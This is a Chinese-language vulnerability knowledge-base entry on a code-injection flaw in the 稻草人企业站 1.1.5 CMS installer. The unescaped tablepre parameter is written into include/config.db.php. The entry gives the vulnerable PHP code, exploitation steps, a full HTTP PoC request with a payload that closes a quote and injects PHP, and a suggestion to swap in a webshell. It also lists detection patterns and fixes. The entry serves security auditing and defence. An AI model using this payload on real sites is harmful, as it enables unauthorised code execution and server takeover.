---
id: web-php-rce-dcr-cms-install-tablepre-config-injection
title: 稻草人企业站 1.1.5 安装向导 tablepre 未转义写入 include/config.db.php：闭合单引号注入 PHP 代码 getshell
type: scenario
domain: web
path: web/php/rce
technique: dcr-cms-install-tablepre-config-injection
tags:
- php
- rce
- installer
- config-injection
- code-injection
- file-write
- cms
- dcr
cve: []
severity: critical
confidence: high
affected_versions: 稻草人企业站 1.1.5（原文审计对象版本；未给出修复版本与影响区间）
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1006
  verified_at: '2026-11-22T03:43:04+08:00'
  notes: 已对照原文全文与全部16张本地图（02-17，图01为外链未下载）核对：安装包 tablepre=dcr_qy_;?><?php phpinfo()?>、install_action.php 第280-298行 write_db_config 字符串拼接写 ../include/config.db.php、D盾记录 config.db.php 创建、访问 /dcr/ 显示 PHP 5.4.45 phpinfo 均与原文一致；PoC参数为截图等价整理（原文另有 sqlite_table/web_url_module 字段）。无sources/source_url/文章ID；dedup top为自身，install-config-unescaped-dbname 与 jms 前缀卡为同模式不同产品，dup-scan 无本篇 pair。未验证点：未复跑 PoC。
url: /docs/web/php/rce/web-php-rce-dcr-cms-install-tablepre-config-injection/
draft: false
kb_aliases:
- 稻草人企业站 getshell
- tablepre 写配置 getshell
- install_action.php 代码注入
- config.db.php 写入 phpinfo
- 安装过程 getshell
---

## 一句话结论

稻草人企业站 1.1.5 的安装流程 `install/install_action.php` 在 `write_db_config()` 里把安装表单参数（含表前缀 `tablepre`）直接拼接进 PHP 配置字符串，再用 `cls_file` 写入 `include/config.db.php`，没有任何转义或白名单；安装请求中令 `tablepre=dcr_qy_';?><?php phpinfo()?>` 即可闭合单引号把 PHP 代码写进配置文件，访问站点任意页面（配置被包含）即执行，构成安装期 getshell。

## 原理

- **写入点**：`install/install_action.php` 的 `write_db_config($db_type,$db_host,$db_name,$db_pass,$db_table,$db_tablepre)` 负责生成数据库配置，代码为纯字符串拼接：
  ```php
  $db_config .= "\$db_tablepre = '" . $db_tablepre . "';\n\n";
  ...
  $cls_file = new cls_file('../include/config.db.php');
  $cls_file->set_text($db_config);
  return $cls_file->write();
  ```
  `$db_tablepre` 来自安装表单 POST，未做 `addslashes`/`var_export`/白名单校验；虽然脚本 `include` 了 `common.func.php`、`app.info.php`，但这两个文件只提供公共函数/常量，并未对写入内容做过滤。
- **注入方式**：单引号字符串里闭合 `'` 后即可写任意 PHP 语句。payload `dcr_qy_';?><?php phpinfo()?>` 生成的配置片段为：
  ```php
  $db_tablepre = 'dcr_qy_';?><?php phpinfo()?>';
  ```
  第一个 `'` 闭合字符串，`?>` 退出 PHP 模式，`<?php phpinfo()?>` 重新进入并执行，剩余 `';` 成为输出文本，文件仍是合法 PHP。
- **触发**：`include/config.db.php` 会被站点入口/公共文件包含，安装完成后访问前台首页（如 `/dcr/`）就会执行配置里的 PHP 代码，页面直接输出 phpinfo（原文图 06），证明配置文件被解析执行。
- **为什么成立**：安装向导把“用户输入”当“代码”写进可执行文件，且配置文件位于 Web 目录内并被应用包含；这属于“写入即代码”的配置注入，不是单纯的 SQL 注入或文件写入。D盾文件监控可见安装过程中 `include/config.db.php`、`include/config.common.php` 被创建/更新（原文图 05）。
- **附带信息泄露**：安装目录安装后未删除，`install/sql_data.txt`、`install/sql_table.txt` 可直接访问，泄露表结构与初始化数据；同时 `install_action.php` 仍可访问，为安装参数注入提供了入口。

## 触发条件

- 目标为稻草人企业站 1.1.5（或使用同款 `write_db_config` 拼接写配置的版本）。
- 安装入口 `/install/install_action.php` 可访问且未加安装锁/未删除安装目录（原文安装完成后仍可重放安装请求）。
- 写入配置文件时未对 `tablepre`（及 `db_host`/`db_name`/`db_pass` 等参数）做转义或白名单。
- `include/config.db.php` 位于 Web 目录且被应用包含执行。

## 利用步骤

1. 访问安装目录，确认 `install_action.php` 可访问；可先读取 `install/sql_data.txt`、`install/sql_table.txt` 了解表结构（信息泄露）。
2. 用 Burp 抓安装提交包，把 `tablepre` 改为 `dcr_qy_';?><?php phpinfo()?>`（其余参数按正常安装填写，数据库可连通即可）。
3. 重放 `action=install` 请求，安装流程调用 `write_db_config()` 把 payload 写入 `include/config.db.php`。
4. 访问站点首页 `/dcr/`（或任意包含配置的页面），配置中的 `phpinfo()` 执行，页面输出 PHP 信息，代码执行成立。
5. 把 `phpinfo()` 换成写文件/一句话木马等代码，进一步控制服务器。

## PoC

```http
POST /dcr/install/install_action.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

action=install&db_type=2&host=localhost&name=root&pass=root&table=dcr&dbs=dcr&tablepre=dcr_qy_';?><?php phpinfo()?>&adminuser=admin&adminpass=admin&web_url=http%3A%2F%2F127.0.0.1%3A88%2Fdcr&web_name=demo
```

```php
// 生成的 include/config.db.php 关键片段
$db_tablepre = 'dcr_qy_';?><?php phpinfo()?>';
```

触发：访问 `http://target/dcr/`，响应为 phpinfo 页面（原文环境 PHP 5.4.45）。未在真实目标复跑。

## 变体与关联

- 同类模式：安装向导把不可信参数写进 PHP 配置的通用链见 [[web-php-rce-install-config-unescaped-dbname]]（dbName 注入）、[[web-php-rce-jms-install-prefix-config-injection]]（表前缀 + JSON 逃逸）；本卡为稻草人企业站 `tablepre` 实例，payload 与写入函数（`cls_file`）不同。
- 变体：可注入参数不限于 `tablepre`，`db_host`/`db_name`/`db_pass`、站点 URL、管理员名等任何进入配置字符串的参数均可；闭合方式可用 `';?>`、`';//` 等。
- 组合链：安装目录未删 + 配置文件可写，可在安装完成后重放；若安装锁存在，可结合任意文件删除删除锁文件后重装（本 CMS 后后台存在 `fmanage_action.php?action=del_file&cpath=` 删除功能，但需管理员）。
- 边界：安装入口已删除/加锁、配置文件移出 Web 根且不可包含、写入前做了 `var_export`/白名单时本链失效。

## 检测与防御

- **请求侧**：安装接口参数（tablepre、db_name 等）中出现单引号、`?>`、`<?php`、`phpinfo`、`eval`、`system` 等；安装完成后仍有人访问 `install/` 目录或重放 `action=install`。
- **内容侧**：监控 `include/config.db.php` 等配置文件创建/修改；文件内容出现 `?><?php`、`phpinfo()`、`system(` 等异常代码；D盾/文件监控记录安装期配置写入可作为排查线索。
- **修复/加固**：安装完成后删除 `install/` 目录并对安装入口加锁；写配置使用 `var_export($value, true)` 或参数化模板，`tablepre` 只允许 `[A-Za-z0-9_]+`；配置文件移出 Web 根或禁止直接访问；安装参数做统一过滤并记录审计日志。
